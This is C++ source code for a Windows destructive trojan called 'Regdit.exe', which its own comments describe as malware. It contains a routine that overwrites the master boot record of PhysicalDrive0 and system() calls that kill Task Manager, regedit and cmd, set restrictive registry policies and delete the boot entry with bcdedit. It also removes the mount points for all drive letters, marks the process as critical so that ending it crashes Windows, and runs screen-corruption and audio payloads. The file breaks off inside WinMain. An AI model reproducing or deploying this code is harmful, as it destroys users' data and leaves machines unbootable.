// Regdit.cpp : Defines the entry point for the application.
//

#include "Regdit.h"

#include <windows.h>
#include <tchar.h>
#include <ctime>
#include <iostream>
#include <windowsx.h>
#pragma comment(lib, "winmm.lib")
#pragma comment(lib,"Msimg32.lib")
#include <math.h>
#include <time.h>
#include "sounds3.h"
#include "noskidrec.h"
#define M_PI   3.14159265358979323846264338327950288
//#define PI   3.14159265358979323846264338327950288
typedef NTSTATUS(NTAPI* NRHEdef)(NTSTATUS, ULONG, ULONG, PULONG, ULONG, PULONG);
typedef NTSTATUS(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef union _RGBQUAD {
	COLORREF rgb;
	struct {
		BYTE b;
		BYTE g;
		BYTE r;
		BYTE Reserved;
	};
}_RGBQUAD, * PRGBQUAD;
typedef struct
{
	FLOAT h;
	FLOAT s;
	FLOAT l;
} HSL;

namespace Colors
{
	//These HSL functions was made by Wipet, credits to him!
	//OBS: I used it in 3 payloads

	//Btw ArTicZera created HSV functions, but it sucks unfortunatelly
	//So I didn't used in this malware.

	HSL rgb2hsl(RGBQUAD rgb)
	{
		HSL hsl;

		BYTE r = rgb.rgbRed;
		BYTE g = rgb.rgbGreen;
		BYTE b = rgb.rgbBlue;

		FLOAT _r = (FLOAT)r / 255.f;
		FLOAT _g = (FLOAT)g / 255.f;
		FLOAT _b = (FLOAT)b / 255.f;

		FLOAT rgbMin = min(min(_r, _g), _b);
		FLOAT rgbMax = max(max(_r, _g), _b);

		FLOAT fDelta = rgbMax - rgbMin;
		FLOAT deltaR;
		FLOAT deltaG;
		FLOAT deltaB;

		FLOAT h = 0.f;
		FLOAT s = 0.f;
		FLOAT l = (FLOAT)((rgbMax + rgbMin) / 2.f);

		if (fDelta != 0.f)
		{
			s = l < .5f ? (FLOAT)(fDelta / (rgbMax + rgbMin)) : (FLOAT)(fDelta / (2.f - rgbMax - rgbMin));
			deltaR = (FLOAT)(((rgbMax - _r) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaG = (FLOAT)(((rgbMax - _g) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaB = (FLOAT)(((rgbMax - _b) / 6.f + (fDelta / 2.f)) / fDelta);

			if (_r == rgbMax)      h = deltaB - deltaG;
			else if (_g == rgbMax) h = (1.f / 3.f) + deltaR - deltaB;
			else if (_b == rgbMax) h = (2.f / 3.f) + deltaG - deltaR;
			if (h < 0.f)           h += 1.f;
			if (h > 1.f)           h -= 1.f;
		}

		hsl.h = h;
		hsl.s = s;
		hsl.l = l;
		return hsl;
	}

	RGBQUAD hsl2rgb(HSL hsl)
	{
		RGBQUAD rgb;

		FLOAT r = hsl.l;
		FLOAT g = hsl.l;
		FLOAT b = hsl.l;

		FLOAT h = hsl.h;
		FLOAT sl = hsl.s;
		FLOAT l = hsl.l;
		FLOAT v = (l <= .5f) ? (l * (1.f + sl)) : (l + sl - l * sl);

		FLOAT m;
		FLOAT sv;
		FLOAT fract;
		FLOAT vsf;
		FLOAT mid1;
		FLOAT mid2;

		INT sextant;

		if (v > 0.f)
		{
			m = l + l - v;
			sv = (v - m) / v;
			h *= 6.f;
			sextant = (INT)h;
			fract = h - sextant;
			vsf = v * sv * fract;
			mid1 = m + vsf;
			mid2 = v - vsf;

			switch (sextant)
			{
			case 0:
				r = v;
				g = mid1;
				b = m;
				break;
			case 1:
				r = mid2;
				g = v;
				b = m;
				break;
			case 2:
				r = m;
				g = v;
				b = mid1;
				break;
			case 3:
				r = m;
				g = mid2;
				b = v;
				break;
			case 4:
				r = mid1;
				g = m;
				b = v;
				break;
			case 5:
				r = v;
				g = m;
				b = mid2;
				break;
			}
		}

		rgb.rgbRed = (BYTE)(r * 255.f);
		rgb.rgbGreen = (BYTE)(g * 255.f);
		rgb.rgbBlue = (BYTE)(b * 255.f);

		return rgb;
	}
}

int stage = 0;
int r = 0, g = 0, b = 0;
COLORREF Hue(int shift) { //credits to Malsteve527 for the NEW hue function (better than GetMBR's)
	switch (stage) {
	case 0:
		r = 255;
		b = 0;
		g < 255 ? g += shift : stage++;
		break;
	case 1:
		g = 255;
		b = 0;
		r > 0 ? r -= shift : stage++;
		break;
	case 2:
		g = 255;
		r = 0;
		b < 255 ? b += shift : stage++;
		break;
	case 3:
		b = 255;
		r = 0;
		g > 0 ? g -= shift : stage++;
		break;
	case 4:
		b = 255;
		g = 0;
		r < 255 ? r += shift : stage++;
		break;
	case 5:
		r = 255;
		g = 0;
		b > 0 ? b -= shift : stage = 0;
		break;
	}

	return RGB(r, g, b);
}


DWORD xs;
VOID SeedXorshift32(DWORD dwSeed) {
	xs = dwSeed;
}
DWORD Xorshift32() {
	xs ^= xs << 13;
	xs ^= xs << 17;
	xs ^= xs << 5;
	return xs;
}

/*COLORREF RndRGB() {
int clr = rand() % 5;
if (clr == 0) return RGB(255, 0, 0); if (clr == 1) return RGB(0, 255, 0); if (clr == 2) return RGB(0, 0, 255); if (clr == 3) return RGB(255, 0, 255); if (clr == 4) return RGB(255, 255, 0);
}*/

DWORD WINAPI MBRWiper(LPVOID lpParam) {
	DWORD dwBytesWritten;
	HANDLE hDevice = CreateFileW(
		L"\\\\.\\PhysicalDrive0", GENERIC_ALL,
		FILE_SHARE_READ | FILE_SHARE_WRITE, 0,
		OPEN_EXISTING, 0, 0);

	WriteFile(hDevice, MasterBootRecord, 32768, &dwBytesWritten, 0);
	return 1;
}
DWORD WINAPI Destory(LPVOID lpParam) {
	system("taskkill /f /im taskmgr.exe");
	system("taskkill /f /im regedit.exe");
	system("taskkill /f /im cmd.exe");
	Sleep(1000);
	system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoRun /t reg_dword /d 1 /f");
	system("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v HideFastUserSwitching /t REG_DWORD /d 1 /f");
	system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer /v NoLogoff /t REG_DWORD /d 1 /f");
	system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableLockWorkstation /t REG_DWORD /d 1 /f");
	system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableChangePassword /t REG_DWORD /d 1 /f");
	system("bcdedit /delete {current}");
	return 1;
}

DWORD WINAPI Destory2(LPVOID lpParam) {
	system("taskkill /f /im taskmgr.exe");
	system("taskkill /f /im regedit.exe");
	system("taskkill /f /im cmd.exe");
	Sleep(1000);
	DeleteVolumeMountPointA("A:\\");
	DeleteVolumeMountPointA("B:\\");
	DeleteVolumeMountPointA("C:\\");
	DeleteVolumeMountPointA("D:\\");
	DeleteVolumeMountPointA("E:\\");
	DeleteVolumeMountPointA("F:\\");
	DeleteVolumeMountPointA("G:\\");
	DeleteVolumeMountPointA("H:\\");
	DeleteVolumeMountPointA("I:\\");
	DeleteVolumeMountPointA("J:\\");
	DeleteVolumeMountPointA("K:\\");
	DeleteVolumeMountPointA("L:\\");
	DeleteVolumeMountPointA("M:\\");
	DeleteVolumeMountPointA("N:\\");
	DeleteVolumeMountPointA("O:\\");
	DeleteVolumeMountPointA("P:\\");
	DeleteVolumeMountPointA("Q:\\");
	DeleteVolumeMountPointA("R:\\");
	DeleteVolumeMountPointA("S:\\");
	DeleteVolumeMountPointA("T:\\");
	DeleteVolumeMountPointA("U:\\");
	DeleteVolumeMountPointA("V:\\");
	DeleteVolumeMountPointA("W:\\");
	DeleteVolumeMountPointA("X:\\");
	DeleteVolumeMountPointA("Y:\\");
	DeleteVolumeMountPointA("Z:\\");
	return 1;
}

LPCWSTR generateRandomUnicodeString(int len) {
	wchar_t* ustr = new wchar_t[len + 1];  // +1 for '\0'
	for (int i = 0; i < len; i++) {
		ustr[i] = (rand() % 256) + 1024;
	}
	ustr[len] = L'\0';
	return ustr;
}
DWORD WINAPI TextProc(LPVOID lpParam) {
	while (true) {
		BOOL CALLBACK EnumChildProc(HWND hwnd, LPARAM lParam);
		EnumChildWindows(GetDesktopWindow(), &EnumChildProc, NULL);
	}
}
BOOL CALLBACK EnumChildProc(HWND hwnd, LPARAM lParam) {
	SendMessageTimeoutW(hwnd, WM_SETTEXT, NULL, (LPARAM)generateRandomUnicodeString(rand() % 26 + 26), SMTO_ABORTIFHUNG, 100, NULL);
	return true;
}

typedef VOID(_stdcall* RtlSetProcessIsCritical) (
	IN BOOLEAN        NewValue,
	OUT PBOOLEAN OldValue,
	IN BOOLEAN     IsWinlogon);

BOOL EnablePriv(LPCWSTR lpszPriv) //enable Privilege
{
	HANDLE hToken;
	LUID luid;
	TOKEN_PRIVILEGES tkprivs;
	ZeroMemory(&tkprivs, sizeof(tkprivs));

	if (!OpenProcessToken(GetCurrentProcess(), (TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY), &hToken))
		return FALSE;

	if (!LookupPrivilegeValue(NULL, lpszPriv, &luid)) {
		CloseHandle(hToken); return FALSE;
	}

	tkprivs.PrivilegeCount = 1;
	tkprivs.Privileges[0].Luid = luid;
	tkprivs.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

	BOOL bRet = AdjustTokenPrivileges(hToken, FALSE, &tkprivs, sizeof(tkprivs), NULL, NULL);
	CloseHandle(hToken);
	return bRet;
}

BOOL ProcessIsCritical()
{
	HANDLE hDLL;
	RtlSetProcessIsCritical fSetCritical;

	hDLL = LoadLibraryA("ntdll.dll");
	if (hDLL != NULL)
	{
		EnablePriv(SE_DEBUG_NAME);
		(fSetCritical) = (RtlSetProcessIsCritical)GetProcAddress((HINSTANCE)hDLL, "RtlSetProcessIsCritical");
		if (!fSetCritical) return 0;
		fSetCritical(1, 0, 0);
		return 1;
	}
	else
		return 0;
}


void reg_add( //credits to Mist0090 because creating registry keys in C++ without sh*tty system() or reg.exe is hell
	HKEY HKey,
	LPCWSTR Subkey,
	LPCWSTR ValueName,
	unsigned long Type,
	unsigned int Value
)
{
	HKEY hKey;
	DWORD dwDisposition;
	LONG result;


	result = RegCreateKeyExW(
		HKey, //HKEY
		Subkey,
		0,
		NULL,
		REG_OPTION_NON_VOLATILE,
		KEY_ALL_ACCESS,
		NULL,
		&hKey,
		&dwDisposition);

	result = RegSetValueExW(
		hKey,
		ValueName,
		0,
		Type,
		(const unsigned char*)&Value,
		(int)sizeof(Value)
	);

	RegCloseKey(hKey);
	return;
}

DWORD WINAPI notaskbar(LPVOID lpvd)
{
	static HWND hShellWnd = ::FindWindow(_T("Shell_TrayWnd"), NULL);
	ShowWindow(hShellWnd, SW_HIDE);
	return 666;
}

DWORD WINAPI shader1(LPVOID lpvd) {
	HDC hdc = GetDC(0);
	int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN), xSize = sh / 13, ySize = 12;
	while (1) {
		hdc = GetDC(0); HDC hdcMem = CreateCompatibleDC(hdc);
		HBITMAP screenshot = CreateCompatibleBitmap(hdc, sw, sh);
		SelectObject(hdcMem, screenshot);
		BitBlt(hdcMem, 0, 0, sw, sh, hdc, 0, 0, SRCCOPY);
		for (int i = 0; i < sh * 2; i++) {
			int wave = sinf(i / ((float)xSize) * M_PI) * (ySize);
			BitBlt(hdcMem, i, 0, 1, sh, hdcMem, i, wave, SRCCOPY);
		}
		for (int i = 0; i < sw * 2; i++) {
			int wave = cosf(i / ((float)xSize) * M_PI) * (ySize);
			BitBlt(hdcMem, 0, i, sw, 1, hdcMem, wave, i, SRCCOPY);
		}
		BitBlt(hdc, 0, 0, sw, sh, hdcMem, 0, 0, SRCCOPY);
		ReleaseDC(0, hdc);
		DeleteDC(hdc); DeleteDC(hdcMem); DeleteObject(screenshot);
	}
}

DWORD WINAPI shader1dot1(LPVOID lpvd) {
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;

	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;

	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;

	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);

	INT i = 0;

	while (1)
	{
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);

		RGBQUAD rgbquadCopy;

		for (int x = 0; x < w; x++)
		{
			for (int y = 0; y < h; y++)
			{
				int index = y * w + x;

				FLOAT fx = (x ^ y | y & x) ^ (i * 6);

				rgbquadCopy = rgbquad[index];

				hslcolor = Colors::rgb2hsl(rgbquadCopy);
				hslcolor.h += fmod(fx / 1500.f + y / h * .1f, 1.1f);
				hslcolor.h = fmod(fx / 3000.f + y / h * .1f, 1.f);
				hslcolor.s = 0.5f;
				hslcolor.l += 1.000000000000000000000000000000000000005f;

				rgbquad[index] = Colors::hsl2rgb(hslcolor);
			}
		}

		i++;
		StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, SRCCOPY);
		ReleaseDC(NULL, hdc); DeleteDC(hdc);
	}

	return 0x00;
}

DWORD WINAPI memz(LPVOID lpParam) {
	int sw, sh;

	while (1) {
		HDC hdc = GetDC(0);
		sw = GetSystemMetrics(SM_CXSCREEN);
		sh = GetSystemMetrics(SM_CYSCREEN);

		// For zooming out, the source area should be larger than the destination area.
		// We shrink the destination area by 40 pixels, so the source area should be larger by the same amount.
		StretchBlt(hdc, 20, 20, sw - 40, sh - 40, hdc, 0, 0, sw, sh, NOTSRCCOPY);
		StretchBlt(hdc, 20, 20, sw - 40, sh - 40, hdc, 0, 0, sw, sh, SRCINVERT);

		ReleaseDC(0, hdc);
		Sleep(1);
	}
}
DWORD WINAPI melt(LPVOID lpvd) {
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	double moveangle = 0;
	while (1) {
		HDC hdc = GetDC(0);
		SelectObject(hdc, CreateSolidBrush(Hue(3)));
		int rx = rand() % sw;
		int ry = rand() % sh;
		BitBlt(hdc, 10, ry, sw, 96, hdc, 0, ry, 0x1900ac010e);
		BitBlt(hdc, -10, ry, sw, -96, hdc, 0, ry, 0x1900ac010e);
		ReleaseDC(0, hdc);
		Sleep(1);
	}
}

DWORD WINAPI slidingscreen(LPVOID lpvd) {
	HBRUSH h;
	HDC hdc;
	int cy;
	int SystemMetrics;

	// Assuming __CheckForDebuggerJustMyCode is a placeholder
	// __CheckForDebuggerJustMyCode(&unk_497034);

	SystemMetrics = GetSystemMetrics(SM_CXSCREEN);
	cy = GetSystemMetrics(SM_CYSCREEN);

	// Seed the random number generator
	std::srand(static_cast<unsigned int>(std::time(0)));

	while (true)
	{
		hdc = GetDC(nullptr);

		int v1 = std::rand() & 0xFF;
		int v2 = (std::rand() & 0xFF) << 8 | v1;

		int v3 = std::rand() & 0xFF;
		int v4 = (std::rand() & 0xFF) << 16 | v2;

		h = CreateSolidBrush(v4);
		SelectObject(hdc, h);

		BitBlt(hdc, 0, 0, SystemMetrics, cy, hdc, -30, 0, NOTSRCCOPY);
		BitBlt(hdc, 0, 0, SystemMetrics, cy, hdc, SystemMetrics - 30, 0, NOTSRCCOPY);

		DeleteObject(h);
		ReleaseDC(nullptr, hdc);

		// Optional: add a sleep duration if needed to control the loop speed
		Sleep(50); // Adjust as needed
	}
}

DWORD WINAPI slidingscreen2(LPVOID lpParam) {
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	_RGBQUAD* data = (_RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(_RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	for (int i = 0;; i++, i %= 3) {
		HDC desk = GetDC(NULL);
		HDC hdcdc = CreateCompatibleDC(desk);
		HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
		SelectObject(hdcdc, hbm);
		BitBlt(hdcdc, 0, 0, w, h, desk, 0, 0, SRCCOPY);
		GetBitmapBits(hbm, w * h * 4, data);
		for (int i = 0; i < w * h; i++) {
			int randPixel = Xorshift32() % w;
			int tempB = GetBValue(data[i].rgb);
			int tempR = GetRValue(data[i].rgb);
			data[i].rgb = RGB(GetRValue(data[randPixel].rgb), int(sqrt(cbrt(data[randPixel].rgb))), GetBValue(data[randPixel].rgb));
			data[randPixel].rgb = RGB(tempR, tempB, tempB);
		}
		SetBitmapBits(hbm, w * h * 4, data);
		BitBlt(desk, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
		DeleteObject(hbm);
		DeleteObject(hdcdc);
		DeleteObject(desk);
	}
	return 0;
}

DWORD WINAPI final(LPVOID lpParam) { //again credits to fr4ctalz
	HDC desk = GetDC(0);
	HWND wnd = GetDesktopWindow();
	int sw = GetSystemMetrics(SM_CXSCREEN); // Use SM_CXSCREEN for screen width
	int sh = GetSystemMetrics(SM_CYSCREEN); // Use SM_CYSCREEN for screen height
	BITMAPINFO bmi = { 40, sw, sh, 1, 24 };
	PRGBTRIPLE rgbtriple;

	// Create a color modifier variable to control the color effect
	int colorModifier = 0;

	for (;;) {
		desk = GetDC(0);
		HDC deskMem = CreateCompatibleDC(desk);
		HBITMAP scr = CreateDIBSection(desk, &bmi, 0, (void**)&rgbtriple, 0, 0);
		SelectObject(deskMem, scr);
		BitBlt(deskMem, 0, 0, sw, sh, desk, 0, 0, SRCCOPY);

		for (int i = 0; i < sw * sh; i++) {
			int x = i % sw, y = i / sw;

			// Apply a color effect based on colorModifier
			rgbtriple[i].rgbtRed += GetRValue(i) & i + colorModifier;
			rgbtriple[i].rgbtGreen -= GetGValue(i) + i - colorModifier;
			rgbtriple[i].rgbtBlue += GetBValue(i) ^ i + colorModifier;

			// Change colorModifier to create dynamic color variation
			colorModifier = (colorModifier + 2) % 69;
		}

		BitBlt(desk, 0, 0, sw, sh, deskMem, 0, 0, SRCCOPY);
		ReleaseDC(wnd, desk);
		DeleteDC(desk);
		DeleteDC(deskMem);
		DeleteObject(scr);
	}
}
DWORD WINAPI textout1(LPVOID lpvd)
{
	int x = GetSystemMetrics(0); int y = GetSystemMetrics(1);
	LPCSTR text = 0;
	LPCSTR text1 = 0;
	while (1)
	{
		HDC hdc = GetDC(0);
		SetBkMode(hdc, 0);
		text = "Regdit.exe";
		SetTextColor(hdc, Hue(3));
		HFONT font = CreateFontA(43, 32, 0, 0, FW_THIN, 0, 1, 0, ANSI_CHARSET, 0, 0, 0, 0, "Baby Kruffy");
		SelectObject(hdc, font);
		TextOutA(hdc, rand() % x, rand() % y, text, strlen(text));
		DeleteObject(font);
		ReleaseDC(0, hdc);
		Sleep(1);
	}
}

DWORD WINAPI icons(LPVOID lpParam) {
	HDC hdc = GetWindowDC(GetDesktopWindow());
	int x = GetSystemMetrics(SM_CXSCREEN);
	int y = GetSystemMetrics(SM_CYSCREEN);
	while (true) {
		hdc = GetWindowDC(GetDesktopWindow());
		x = GetSystemMetrics(SM_CXSCREEN);
		y = GetSystemMetrics(SM_CYSCREEN);
		DrawIcon(hdc, rand() % x, rand() % y, LoadIcon(0, IDI_ERROR));
		Sleep(10);
		DrawIcon(hdc, rand() % x, rand() % y, LoadIcon(0, IDI_WARNING));
		Sleep(10);
		DrawIcon(hdc, rand() % x, rand() % y, LoadIcon(0, IDI_APPLICATION));
		Sleep(10);
		DrawIcon(hdc, rand() % x, rand() % y, LoadIcon(0, IDI_SHIELD));
		Sleep(10);
		ReleaseDC(0, hdc);
	}
}

DWORD WINAPI masher(LPVOID lpParam) {
	HDC desk = GetDC(0); HWND wnd = GetDesktopWindow();
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	BITMAPINFO bmi = { 40, sw, sh, 1, 24 };
	PRGBTRIPLE rgbtriple;
	for (;;) {
		desk = GetDC(0);
		HDC deskMem = CreateCompatibleDC(desk);
		HBITMAP scr = CreateDIBSection(desk, &bmi, 0, (void**)&rgbtriple, 0, 0);
		SelectObject(deskMem, scr);
		BitBlt(deskMem, 0, 0, sw, sh, desk, 0, 0, SRCCOPY);
		for (int i = 0; i < sw * sh; i++) {
			int x = i % sw, y = i / sh, t = y ^ y | x;
			int average = round((float)(rgbtriple[i].rgbtBlue + rgbtriple[i].rgbtRed + rgbtriple[i].rgbtGreen) / 3);
			//int fx = (x ^ y | x & y | y + x);

			rgbtriple[i].rgbtRed ^= average + GetRValue(i) & i;
			rgbtriple[i].rgbtGreen = average + GetRValue(i) * i;
			rgbtriple[i].rgbtRed ^= average + GetRValue(i) ^ i;
		}
		BitBlt(desk, 0, 0, sw, sh, deskMem, 0, 0, SRCCOPY);
		BitBlt(desk, rand() % 5, rand() % 5, sw, sh, deskMem, rand() % 5, rand() % 5, SRCCOPY);
		BitBlt(desk, rand() % 5, rand() % 5, rand() % sw, rand() % sh, deskMem, rand() % 5, rand() % 5, SRCCOPY);
		ReleaseDC(wnd, desk);
		DeleteDC(desk); DeleteDC(deskMem); DeleteObject(scr); DeleteObject(wnd); DeleteObject(rgbtriple); DeleteObject(&sw); DeleteObject(&sh); DeleteObject(&bmi);
	}
}

VOID WINAPI sound1() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 16050, 16050, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char buffer[16050 * 20] = {};
	for (DWORD t = 0; t < sizeof(buffer); ++t)
		buffer[t] = static_cast<char>(128 * sin((((t >> 8 & t >> 4) >> ((t >> 10) & (t >> 8) & 31)) * t) / 40.75) + 128);

	WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
}

VOID WINAPI sound2() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char buffer[8000 * 20] = {};
	for (DWORD t = 0; t < sizeof(buffer); ++t)
		buffer[t] = static_cast<char>(128 * sin(((t >> 2) * (((t >> 10 & 7) * t & 12) < (((t >> 8 & 5) + 2) * t & 25))) / 40.75) + 128);

	WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
}

VOID WINAPI sound3() {
	CreateDirectoryA("C:\\Temp", 0);
	DWORD dwBytesWritten;
	HANDLE bytebeat3 = CreateFileW(
		L"C:\\Temp\\sounds3.wav", GENERIC_ALL,
		FILE_SHARE_READ | FILE_SHARE_WRITE, 0,
		CREATE_ALWAYS, 0, 0);

	WriteFile(bytebeat3, sounds3, 3528044, &dwBytesWritten, 0); // write the file to the handle
	CloseHandle(bytebeat3);
	PlaySoundW(L"C:\\Temp\\sounds3.wav", NULL, SND_FILENAME | SND_ASYNC);
}

VOID WINAPI sound4() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char buffer[8000 * 20] = {};
	for (DWORD t = 0; t < sizeof(buffer); ++t)
		buffer[t] = static_cast<char>(128 * sin((((((t >> 9) | 1) + t ^ t ^ ((t - 1200) ^ t) >> 15) * t)) / 40.75) + 128);

	WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
}

VOID WINAPI sound5() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char buffer[8000 * 20] = {};
	for (DWORD t = 0; t < sizeof(buffer); ++t)
		buffer[t] = static_cast<char>(t % 25) * ((t >> 10) | (t >> 4)) * t & ((t >> 8) | (t >> 10));

	WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
}

VOID WINAPI sound6() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11050, 11050, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char buffer[11050 * 20] = {};
	for (DWORD t = 0; t < sizeof(buffer); ++t)
		buffer[t] = static_cast<char>((t >> ((t << 2) * 5 & 31)) & 9 & (t >> 7) | t * 3 & (t / 12)) - 10;

	WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
}

VOID WINAPI sound7() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11050, 11050, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char buffer[11050 * 20] = {};
	for (DWORD t = 0; t < sizeof(buffer); ++t)
		buffer[t] = static_cast<char>((t * 10 >> 10) | (t * 6 >> 3)) * 40;

	WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
}



int CALLBACK WinMain(
	HINSTANCE hInstance, HINSTANCE hPrevInstance,
	LPSTR     lpCmdLine, int       nCmdShow
)
{
	if (MessageBoxW(NULL, L"W̷A̴R̷N̴I̸N̵G̴!̴ Y̷o̷u̴ ̶h̴a̸v̷e̵ ̴r̶u̵n̸ ̵a̷ ̶t̷r̷o̸j̵a̵n̷ ̴k̵n̴o̸w̶n̸ ̶a̷s̴ ̸ Regdit.exe t̴h̷a̴t̵ ̸h̸a̵s̷ ̷f̵u̶l̸l̷ ̴c̶a̷p̶a̵c̷i̷t̵y̶ ̷t̶o̶ ̴d̷e̸l̴e̸t̵e̷ ̶a̵l̸l̴ ̴o̶f̸ ̵y̷o̴u̵r̶ ̷d̶a̸t̷a̸ ̵a̸n̴d̶ ̶y̵o̷u̷r̸ ̷o̵p̴e̶r̵a̴t̸i̴n̷g̴ ̴s̵y̷s̶t̴e̴m̷. B̶y̷ ̸c̶o̴n̶t̸i̷n̸u̸i̶n̵g̷, ̸ ̵y̷o̸u̷ ̸a̴c̵k̷n̵o̴w̷l̶e̵d̷g̵e̴ ̵t̶h̴a̵t̸ ̶t̶h̸e̸ ̴c̴r̸e̸a̴t̶o̸r̴ ̵w̷i̵l̸l̵ ̴n̶o̶t̶ ̸b̸e̵ ̷r̶e̴s̴p̴o̶n̸s̸i̵b̶l̷e̴ ̶f̵o̶r̷ ̵a̶n̷y̴ ̶d̵a̴m̷a̷g̶e̴ ̵c̶a̴u̸s̸e̵d̷. I̵t̸ ̷i̸s̴ ̷h̸i̴g̶h̵l̸y̷ ̴r̵e̸c̸o̵m̴m̸e̴n̷d̸e̷d̵ ̴t̸h̶a̴t̸ ̷y̸o̴u̸ ̷r̵u̶n̸ ̷t̶h̷i̸s̸ ̸i̸n̸ ̶a̷ ̶t̵e̶s̷t̴i̷n̴g̷ ̸v̷i̵r̴t̶u̷a̴l̸ ̵m̸a̸c̴h̶i̷n̸e̵ ̵w̵i̸t̴h̴ ̸a̵ ̴s̸n̷a̶p̶s̴h̴o̷t̵ ̶c̶r̶e̴a̷t̵e̶d̵ ̸b̸e̵f̶o̸r̷e̷ ̷e̵x̷e̷c̷u̷t̴i̴o̸n̵. A̸R̸E̷ ̸Y̷O̷U̷ ̴S̵U̵R̴E̷ ̵Y̴O̷U̴ ̵W̵A̸N̷T̸ ̴T̵O̶ ̴R̸U̵N̴ ̷T̶H̶I̷S̶ ? ̷ ", L"Regdit.exe by Underwater Tiny Kong & yuki aim/Clutterxmodz", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
	{
		ExitProcess(0);
	}
	else
	{
